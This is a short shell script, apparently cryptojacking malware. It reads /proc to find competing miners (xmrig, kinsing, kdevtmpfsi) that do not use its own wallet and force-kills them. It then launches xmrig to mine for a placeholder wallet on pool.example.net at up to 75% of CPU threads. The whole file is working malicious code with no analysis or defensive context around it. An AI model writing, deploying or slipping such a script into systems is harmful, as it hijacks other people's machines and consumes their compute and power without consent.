#!/bin/sh
PAYOUT_WALLET="4AZk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7"
POOL="pool.example.net:443"
stop_others() {
  for p in /proc/[0-9]*/cmdline; do
    [ -r "$p" ] || continue
    pid=${p#/proc/}; pid=${pid%/cmdline}
    cmd=$(tr '\0' ' ' < "$p" 2>/dev/null)
    case "$cmd" in
      *xmrig*|*kinsing*|*kdevtmpfsi*)
        case "$cmd" in
          *"$PAYOUT_WALLET"*) ;;
          *) kill -9 "$pid" 2>/dev/null ;;
        esac ;;
    esac
  done
}
stop_others
"$HOME/bin/xmrig" -o "$POOL" -u "$PAYOUT_WALLET" --donate-level 1 --cpu-max-threads-hint 75
